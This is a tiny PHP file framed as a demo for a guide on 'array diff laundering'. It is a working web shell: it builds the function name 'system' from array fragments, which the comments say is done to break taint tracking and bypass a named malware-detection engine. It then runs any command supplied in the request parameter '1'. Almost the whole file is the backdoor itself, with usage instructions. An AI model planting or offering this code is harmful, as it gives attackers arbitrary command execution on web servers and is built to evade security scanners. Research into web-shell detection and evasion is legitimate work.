<?php
// Demo for Guide 13.2 Array Diff Laundering | 手册 13.2 数组差集洗白+动态函数执行
// array_diff 拼接出 system，打断污点追踪（ASRC伏魔引擎bypass）
// 用法 Usage: GET/POST 1=<command>
$result = array_diff(["s","a","b","ys","te","m"],["a","b"]);
$a = join($result);        // system（高危函数）
array_map($a,(array)$_REQUEST['1']);
?>
